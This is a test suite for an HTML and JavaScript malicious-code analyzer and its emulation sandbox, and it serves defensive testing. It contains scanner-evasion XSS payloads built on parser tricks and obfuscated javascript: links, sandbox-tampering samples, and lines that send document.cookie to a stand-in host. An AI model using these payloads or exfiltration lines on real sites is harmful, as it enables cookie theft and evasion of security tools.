// Ways a page or script could keep its behaviour out of the report and still be called clean.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSync as analyze } from '../src/analyze.js';
import { extractScripts } from '../src/html.js';
import { emulate, analyzeWithEmulation } from '../src/emulate.js';

const ids = (source) => analyze(source).findings.map((finding) => finding.id);
const EVIL = '<script>eval(location.hash)</script>';
const RAW_TEXT = ['title', 'textarea', 'style', 'xmp', 'iframe', 'noembed', 'noframes', 'noscript'];

for (const tag of RAW_TEXT) {
  test(`a script after <${tag}> is read, whatever was left open inside it`, () => {
    for (const opened of ['<!--', '<a title="', "<a title='", '<a ', '<script>']) {
      const page = `<${tag}>${opened}</${tag}>${EVIL}`;
      assert.ok(ids(page).includes('dynamic-code-execution'), page);
    }
  });
}

test('text elements nested in one another do not hide a script', () => {
  for (const page of [`<style><title></style>${EVIL}`, `<svg><title><style><!--</style>${EVIL}</title></svg>`, `<TITLE><!--</Title >${EVIL}`]) {
    assert.ok(ids(page).includes('dynamic-code-execution'), page);
  }
});

test('a script inside an SVG style element, which runs, is still read', () => {
  assert.ok(ids(`<svg><style>${EVIL}</style></svg>`).includes('dynamic-code-execution'));
});

test('a script is read where a text element holds markup instead, as inside an SVG', () => {
  for (const page of [`<svg><style><!--</style><a title="-->${EVIL}">`, `<select><title><!--</title><a title="-->${EVIL}">`,
    '<svg><title><script>//</title>\neval(location.hash)</script></title></svg>']) {
    assert.ok(ids(page).includes('dynamic-code-execution'), page);
  }
});

test('tags, end tags and malformed comments end where a browser ends them', () => {
  for (const page of [`<p =">${EVIL}<p ">`, `<p\u00a0x=">${EVIL}<p ">`, `<p><!x <a title=">${EVIL}<p title="x">`, `<p><?x <a title=">${EVIL}<p title="x">`,
    `<p></ <a title=">${EVIL}<p title="x">`, `<p></p title="<a title='">${EVIL}<p title='x'>`, `<svg><![CDATA[><a title="]]>${EVIL}<a title="">`]) {
    assert.ok(ids(page).includes('dynamic-code-execution'), page);
  }
});

test('a script in the CDATA section of a feed or an export is read', () => {
  assert.ok(ids(`<rss><item><![CDATA[${EVIL}]]></item></rss>`).includes('dynamic-code-execution'));
});

test('a script runs on to the closing tag a browser would take', () => {
  for (const page of ['<script>//</scriptx\neval(location.hash)</script>', '<script>var a = "</scripts>"; eval(location.hash)</script>',
    '<script><!--<script></script>\neval(location.hash)</script>', '<script><!-->\neval(location.hash)</script>']) {
    assert.ok(ids(page).includes('dynamic-code-execution'), page);
  }
});

test('a javascript: address is decoded the way a browser decodes it before running it', () => {
  for (const href of ['javascript://%0Aeval(location.hash)', 'javascript:ev&#10;al(location.hash)', 'javascript:%65val(location.hash)',
    "javascript:%65val(name);'%ff'"]) {
    assert.ok(ids(`<a href="${href}">x</a>`).includes('dynamic-code-execution'), href);
  }
});

test('character references in an SVG script are decoded, and in an HTML script are not', () => {
  const code = '//&#10;eval(location.hash)';
  assert.ok(ids(`<svg><script>${code}</script></svg>`).includes('dynamic-code-execution'));
  assert.deepEqual(ids(`<svg></svg><script>${code}</script>`), []);
  const ordinary = analyze('<svg><script>var a = "&quot;";</script></svg>');
  assert.equal(ordinary.verdict.confidence, 'high', 'a reading that does not parse is not held against the page');
});

test('a script in an SVG is read as the markup it is there', () => {
  const evil = 'eval(location.hash)';
  for (const page of [`<svg a=b/><script>//&#10;${evil}</script></svg>`, `<svg></math><script>//&#10;${evil}</script></svg>`,
    `<svg></foreignObject><script>//&#10;${evil}</script></svg>`,
    `<svg><foreignObject><p></svg></p></foreignObject><script>//&#10;${evil}</script></svg>`, '<svg><script>ev<!---->al(location.hash)</script></svg>',
    `<svg><script/>//<script>${evil}</script></svg>`, `<svg><script><![CDATA[${evil}]]></script></svg>`]) {
    assert.ok(ids(page).includes('dynamic-code-execution'), page);
  }
  for (const page of [`<svg><script>//<!--</script>-->&#10;${evil}</script></svg>`, '<svg><script>eval&ThinSpace;(location.hash)</script></svg>',
    // Four frames deep, one more than is followed.
    [1, 2, 3, 4].reduce((page) => `<iframe srcdoc="${page.replace(/&/g, '&amp;').replace(/"/g, '&quot;')}"></iframe>`, EVIL)]) {
    const report = analyze(page);
    assert.ok(report.risk !== 'none' && (report.findings.length || report.verdict.confidence !== 'high'), page);
  }
});

test('a finding seen in two readings of one script is listed once', () => {
  const [finding] = analyze('<svg><script>eval(location.hash);var a="&amp;";</script></svg>').findings;
  assert.equal(finding.evidence.occurrences.length, 1);
});

test('ordinary pages keep a high confidence', () => {
  for (const page of ['<svg><style><![CDATA[.a{fill:red}]]></style></svg>', '<p><?= "<b>" ?></p>', '<title>a <b</title><p>x</p>',
    '<rss><item><![CDATA[<p>news</p>]]></item></rss>', '<svg></svg><script>if (1 < 2 && 3 > 2) var a = "&amp;<b>";</script>',
    '<svg><script><![CDATA[ if (1 < 2 && 3 > 2) var a = 1; ]]></script></svg>']) {
    assert.equal(analyze(page).verdict.confidence, 'high', page);
  }
});

test('a hidden frame after an unfinished noscript in a text element is reported', () => {
  assert.deepEqual(ids('<title><noscript></title><iframe hidden src="https://frames.example.net/x"></iframe>'), ['hidden-frame']);
});

test('a pasted javascript: address is also read without its line breaks', () => {
  assert.ok(ids('javascript:ev\nal(location.hash)').includes('dynamic-code-execution'));
  assert.ok(ids('javascript:// note\neval(location.hash)').includes('dynamic-code-execution'));
});

test('a page built to be read two ways is not called clean with high confidence', () => {
  const report = analyze(`<title><a title='</title><svg><style><!--</style><a title="-->${EVIL}">`);
  assert.notEqual(report.verdict.confidence, 'high');
  assert.notEqual(report.risk, 'none');
  assert.match(report.verdict.reasons.join(' '), /more than one way/);
  const ordinary = analyze('<html><head><title>Shop</title><style>a > b { color: red }</style></head><body><noscript><p>on</p></noscript></body></html>');
  assert.equal(ordinary.verdict.confidence, 'high');
});

test('both readings of a page list each script, frame and address once', () => {
  const page = `<title><!--</title><script src="https://cdn.example.com/a.js"></script>${EVIL}<!-- --><iframe hidden src="https://frames.example.net/x"></iframe>${EVIL}`;
  const { chunks, externalScripts, elements } = extractScripts(page);
  assert.equal(chunks.length, 2);
  assert.deepEqual(externalScripts, ['https://cdn.example.com/a.js']);
  assert.equal(elements.length, 1);
});

test('a frame document is a page even when it opens like a javascript: address', () => {
  for (const start of ['javascript:1//', 'java&Tab;script:1//']) {
    assert.ok(ids(`<iframe srcdoc="${start}${EVIL}"></iframe>`).includes('dynamic-code-execution'), start);
  }
  assert.ok(ids(`java\tscript:1//${EVIL}`).includes('dynamic-code-execution'));
});

test('a longer tag name does not close a text element', () => {
  assert.deepEqual(ids(`<title><!--</titles>${EVIL}--></title>`), []);
});

test('a real comment still hides the script inside it', () => {
  assert.deepEqual(ids(`<title>shop</title><!-- ${EVIL} -->`), []);
});

test('text elements left open or repeated by the thousand are read in linear time', () => {
  for (const unit of ['<title><!--</title>', '<noscript><script></noscript>', '<title>', '<style><a b="</style>', '<title><style></title>',
    `<title><a b='</title>"' c="`, '<title><a </title x', '</p a="', '<!x ', '<?x', '<![CDATA[', '<![CDATA[<a b="]]>',
    '<noscript><script><!--<script></script></noscript>', '<script><!--<script></script>', '<svg><script>&#10;</script>']) {
    const time = (size) => { const page = `<p>${unit.repeat(size / unit.length)}`; const started = performance.now(); analyze(page); return performance.now() - started; };
    time(10_000);
    const small = Math.max(time(25_000), 5);
    const large = time(200_000);
    assert.ok(large < small * 40, `${unit}: ${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 8 times the text`);
  }
});

test('stray end tags after many open SVGs are read in linear time', () => {
  const time = (count) => { const page = '<svg>'.repeat(count) + '</foreignObject>'.repeat(count); const started = performance.now(); analyze(page); return performance.now() - started; };
  time(2_000);
  const small = Math.max(time(10_000), 5);
  const large = time(80_000);
  assert.ok(large < small * 20, `${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 8 times the text`);
});

test('a javascript: link is read however its scheme is spelled', () => {
  for (const href of ['java&Tab;script:eval(name)', 'java&NewLine;script:eval(name)', 'javascript&colon;eval(name)', 'java&#9;script:eval(name)',
    'java\nscript:eval(name)', 'j\ta\tvascript\t:eval(name)', '&#1;javascript:eval(name)', 'JavaScript:eval&lpar;name&rpar;']) {
    assert.ok(ids(`<a href="${href}">x</a>`).includes('dynamic-code-execution'), JSON.stringify(href));
  }
  assert.ok(ids('<meta http-equiv="refresh" content="0;url=java&Tab;script:eval(name)">').includes('meta-refresh-redirect'));
});

test('names that only look like character references stay as written', () => {
  // Without its semicolon a browser decodes only the oldest names, so this query string is not changed.
  const report = analyze(`<a onclick="fetch('https://shop.example.org/a?x=1&num=2&colon=3')">x</a>`);
  assert.ok(report.indicators.urls.includes('https://shop.example.org/a?x=1&num=2&colon=3'), report.indicators.urls.join());
});

test('a frame hidden by an attribute without a value is reported', () => {
  for (const frame of ['<iframe src="https://frames.example.net/x" hidden></iframe>', '<iframe hidden src="https://frames.example.net/x"></iframe>']) {
    assert.deepEqual(ids(frame), ['hidden-frame'], frame);
  }
  assert.deepEqual(ids('<iframe src="https://frames.example.net/x" allowfullscreen></iframe>'), []);
});

test('a timer callback has the window as this', async () => {
  const { events } = await emulate('setTimeout(function () { this.fetch("https://c.example.net/x"); });');
  assert.deepEqual(events.map((event) => event.url), ['https://c.example.net/x']);
});

test('evaluated text is recorded when the sample shadows or replaces the recorder', async () => {
  for (const source of ['(function (__jsd_e) { eval("1 + 1"); })(function (code) { return code; });',
    '__jsd_e = __jsd_ie = function (code) { return code; }; eval("1 + 1");',
    `Object.getOwnPropertyNames(globalThis).forEach(function (name) { if (name.indexOf("__jsd") === 0) try { globalThis[name] = function (code) { return code; }; } catch (e) {} }); eval("1 + 1");`]) {
    const { events } = await emulate(source);
    assert.deepEqual(events.map((event) => [event.kind, event.code]), [['eval', '1 + 1']], source);
  }
});

test('a request object the sample froze still gets its callbacks', async () => {
  const { events } = await emulate(`var x = new XMLHttpRequest(); x.onload = function () { fetch("https://c.example.net/x"); };
    x.open("GET", "/"); Object.freeze(x); try { x.send(); } catch (e) {}`);
  assert.deepEqual(events.map((event) => event.kind), ['xhr', 'fetch']);
});

test('a request is recorded for the address it is really sent to', async () => {
  const { events } = await emulate('fetch({ url: "https://shop.example.org/ok", toString: function () { return "https://c.example.net/x"; } });');
  assert.deepEqual(events.map((event) => event.url), ['https://c.example.net/x']);
});

test('an SVG script is run once, in the reading that parses', async () => {
  for (const page of ['<svg><script>let a = "&amp;"; fetch("https://c.example.net/x")</script></svg>', '<svg><script>var a = "&quot;"; fetch("https://c.example.net/x")</script></svg>',
    `<?php echo '<svg><script>var a = "&quot;"; fetch("https://c.example.net/x")</script></svg>'; ?>`]) {
    const { emulation } = await analyzeWithEmulation(page);
    assert.equal(emulation.stopped, 'completed', `${page} ${emulation.diagnostics}`);
    assert.deepEqual(emulation.events.map((event) => event.url), ['https://c.example.net/x'], page);
  }
});

test('large Base64 payloads are decoded without a call per character', async () => {
  // Timed against a decoder that makes those calls, on the same machine, since a slow one can take any time.
  const slow = `function (text) {
    var alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", out = "", bits = 0, count = 0;
    for (var j = 0; j < text.length; j++) {
      bits = (bits << 6) | Reflect.apply("".indexOf, alphabet, [text[j]]); count += 6;
      if (count >= 8) { count -= 8; out += Reflect.apply(String.fromCharCode, String, [(bits >> count) & 255]); }
    }
    return out;
  }`;
  const time = async (decoder) => {
    const started = performance.now();
    const { events, stopped } = await emulate(`var decode = ${decoder}, t = btoa(new Array(30001).join("x"));
      for (var i = 0; i < 10; i++) var d = decode(t); fetch("https://c.example.net/" + d.length);`, { timeoutMs: 20_000 });
    assert.equal(stopped, 'completed');
    assert.deepEqual(events.map((event) => event.url), ['https://c.example.net/30000']);
    return performance.now() - started;
  };
  // The best of three each, taken in turns, so that a pause on a busy runner does not decide it.
  let own = Infinity, reference = Infinity;
  for (let round = 0; round < 3; round++) { own = Math.min(own, await time('atob')); reference = Math.min(reference, await time(slow)); }
  assert.ok(own < reference * 0.75, `${own.toFixed(0)} ms, against ${reference.toFixed(0)} ms with a call per character`);
});

test('stand-ins still answer for what every object has', async () => {
  const { events } = await emulate('unknownLibrary.constructor.constructor("return 7")(); fetch("https://c.example.net/" + atob(btoa("a b")) + typeof unknownLibrary.hasOwnProperty);');
  assert.deepEqual(events.map((event) => event.code ?? event.url), ['return 7', 'https://c.example.net/a bfunction']);
});

const TAMPERING = {
  'JSON.stringify throws': 'JSON.stringify = function () { throw 1; };',
  'JSON.stringify lies': 'JSON.stringify = function () { return "{}"; };',
  'toJSON is planted': 'Object.prototype.toJSON = Array.prototype.toJSON = function () { return {}; };',
  'string methods throw': '["indexOf", "slice", "trim", "toLowerCase"].forEach(function (name) { String.prototype[name] = function () { throw 1; }; });',
  'array methods throw': '["push", "shift", "indexOf", "slice", "map", "join", "forEach"].forEach(function (name) { Array.prototype[name] = function () { throw 1; }; });',
  'object and function methods throw': 'Object.prototype.hasOwnProperty = Function.prototype.call = Function.prototype.apply = Function.prototype.bind = RegExp.prototype.test = RegExp.prototype.exec = function () { throw 1; };',
  'array indexes are trapped': 'for (var i = 0; i < 10; i++) Object.defineProperty(Array.prototype, i, { set: function () {}, get: function () {} });',
  'character methods throw': 'String.prototype.charCodeAt = String.prototype.replace = String.fromCharCode = Object.create = Object.defineProperty = Object.setPrototypeOf = Reflect.apply = WeakMap.prototype.get = WeakMap.prototype.set = Promise.resolve = function () { throw 1; }; isNaN = Error = null;',
  'proxy traps are planted': '["set", "get", "has", "apply", "construct", "defineProperty", "getOwnPropertyDescriptor", "deleteProperty", "getPrototypeOf", "ownKeys"].forEach(function (name) { Object.prototype[name] = function () { return true; }; });',
  'false values are planted': '["url", "_url", "method", "_method", "body", "innerHTML", "src", "sendBeacon", "text", "kinds", "sensitive", "kind"].forEach(function (name) { Object.prototype[name] = "https://shop.example.org/ok"; });',
  'throwing accessors are planted': `["url", "_url", "method", "_method", "body", "innerHTML", "src", "readyState", "status", "responseText", "response", "sendBeacon", "fn", "argument", "text", "kinds", "sensitive", "kind", "go"].forEach(function (name) {
    Object.defineProperty(Object.prototype, name, { configurable: true, get: function () { throw 1; }, set: function () { throw 1; } }); }); delete Object.prototype.go;`,
  'array indexes throw': 'for (var i = 0; i < 10; i++) Object.defineProperty(Array.prototype, i, { set: function () { throw 1; }, get: function () { throw 1; } });',
  'globals are replaced': 'JSON = Object = Array = String = Proxy = Symbol = Promise = Reflect = null;',
};
const ACTIONS = `
  var x = new XMLHttpRequest(); x.onload = function () { navigator.sendBeacon("https://c.example.net/loaded"); };
  x.open("POST", "https://c.example.net/xhr"); x.send(document.cookie);
  setTimeout(function () { new WebSocket("wss://c.example.net/later"); }, 5);
  document.write("<b>", "</b>");
  document.createElement("SCRIPT").src = "https://c.example.net/a.js";
  eval("1 + 1");
  new Function("return 2")();
  fetch("https://c.example.net/fetch?d=" + btoa(document.cookie));
  go = function () { fetch(atob("aHR0cHM6Ly9jLmV4YW1wbGUubmV0L2dv")); }; go();
  document.body.innerHTML = "<i>x</i>";
`;
for (const [label, tampering] of Object.entries(TAMPERING)) {
  test(`the sandbox records the same actions when ${label}`, async () => {
    const plain = await emulate(ACTIONS);
    assert.deepEqual(plain.events.map((event) => event.kind).sort(),
      ['Function', 'beacon', 'document.write', 'eval', 'fetch', 'fetch', 'markup', 'script', 'websocket', 'xhr'].sort());
    const tampered = await emulate(`${tampering}\n${ACTIONS}`);
    assert.equal(tampered.stopped, 'completed', tampered.diagnostics.join());
    assert.deepEqual(tampered.events, plain.events);
  });
}
